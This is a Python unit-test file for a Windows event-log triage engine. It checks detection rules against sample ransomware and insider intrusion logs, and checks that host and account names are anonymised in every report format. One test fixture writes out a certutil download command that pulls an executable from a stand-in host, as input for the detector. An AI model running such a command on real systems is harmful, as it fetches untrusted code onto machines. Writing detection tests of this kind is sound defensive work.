"""Python detection engine tests covering WET001..WET018 and clean baselines."""

import unittest
from pathlib import Path

from win_event_triage.engine import analyze_events
from win_event_triage.models import NormalizedEvent
from win_event_triage.parsers import parse_events_file
from win_event_triage.reporters import render_report

SAMPLES = Path(__file__).resolve().parents[2] / "samples"


class TestWinEventRules(unittest.TestCase):
    def test_ransomware_chain_triggers_core_rules(self):
        events = parse_events_file(SAMPLES / "ransomware-intrusion.json")
        rep = analyze_events(events, source_label="ransomware-intrusion.json")
        ids = {f.rule_id for f in rep.findings}
        for expected in ("WET001", "WET002", "WET003", "WET005", "WET008", "WET010", "WET011", "WET012", "WET014", "WET015", "WET017"):
            self.assertIn(expected, ids, f"Missing expected rule {expected}")
        self.assertEqual(rep.risk_score(), 100)

    def test_insider_escalation_and_dcsync(self):
        events = parse_events_file(SAMPLES / "insider-lateral-movement.json")
        rep = analyze_events(events, source_label="insider-lateral-movement.json")
        ids = {f.rule_id for f in rep.findings}
        for expected in ("WET004", "WET006", "WET007", "WET009", "WET013", "WET015", "WET016", "WET018"):
            self.assertIn(expected, ids, f"Missing expected rule {expected}")

    def test_clean_baseline_zero_findings(self):
        events = parse_events_file(SAMPLES / "clean-baseline.json")
        rep = analyze_events(events, source_label="clean-baseline.json")
        self.assertEqual(rep.findings, [])
        self.assertEqual(rep.risk_score(), 0)

    def test_anonymize_hides_hosts_and_accounts(self):
        ev = [
            NormalizedEvent(
                event_id=1102,
                time_created="2026-11-25T10:00:00Z",
                computer="DC01.contoso.lab",
                data={"SubjectUserName": "sec-operator"},
            )
        ]
        rep = analyze_events(ev, anonymize=True)
        self.assertEqual(len(rep.findings), 1)
        self.assertTrue(rep.findings[0].computer.startswith("ANON-"))
        self.assertTrue(rep.findings[0].account.startswith("ANON-"))

    def test_anonymized_label_repeats_inside_a_report_and_changes_in_the_next(self):
        ev = [
            NormalizedEvent(event_id=1102, time_created=f"2026-11-25T1{i}:00:00Z", computer="DC01.contoso.lab", data={})
            for i in (0, 1)
        ]
        first, second = (analyze_events(ev, anonymize=True) for _ in range(2))
        self.assertEqual(first.findings[0].computer, first.findings[1].computer)
        self.assertRegex(first.findings[0].computer, r"^ANON-[0-9a-f]{16}$")
        self.assertNotEqual(first.findings[0].computer, second.findings[0].computer)

    def test_no_name_of_the_samples_survives_in_any_format(self):
        names = ("adm-tier1", "ops-sec01", "svc-audit-temp", "svc-backup", "fin-analyst", "srv-app01", "srv-file02", "srv-sql01", "dc01")
        seen = set()
        for sample in ("ransomware-intrusion", "insider-lateral-movement"):
            events = parse_events_file(SAMPLES / f"{sample}.json")
            plain = render_report(analyze_events(events), "json").lower()
            seen |= {n for n in names if n in plain}
            rep = analyze_events(events, anonymize=True)
            self.assertEqual([f.rule_id for f in rep.findings], [f.rule_id for f in analyze_events(events).findings])
            for fmt in ("terminal", "json", "csv", "markdown", "html"):
                out = render_report(rep, fmt).lower()
                self.assertEqual([n for n in names if n in out], [], fmt)
        self.assertGreaterEqual(len(seen), 4)

    def test_every_way_of_writing_a_name_gets_the_same_label(self):
        def ev(eid, minute, **data):
            return NormalizedEvent(event_id=eid, time_created=f"2026-11-25T10:{minute:02}:00Z", computer="WS7.corp.test", data=data)

        rep = analyze_events(
            [
                ev(4732, 0, TargetUserName="Administrators", MemberName=r"CN=Silva\, Maria,OU=IT,DC=corp,DC=test", SubjectUserName=r"CORP\joana"),
                ev(4719, 1, SubjectUserName="JOANA@corp.test"),
                ev(4688, 2, SubjectUserName="joana", CommandLine="x" * 99 + r" \\ws7\c$ joana certutil -urlcache"),
                ev(4688, 3, SubjectUserName="joana", CommandLine=r"certutil -urlcache -f https://x.test C:\Users\joana\a.exe"),
            ],
            anonymize=True,
        )
        text = " ".join(f"{f.computer} {f.account} {f.evidence}" for f in rep.findings).lower()
        for name in ("joana", "silva", "maria", "ws7", " jo"):
            self.assertNotIn(name, text)
        self.assertIn("administrators", text)
        actor = {f.account for f in rep.findings if f.rule_id in ("WET013", "WET016")}
        self.assertEqual(len(actor), 1)


if __name__ == "__main__":
    unittest.main()
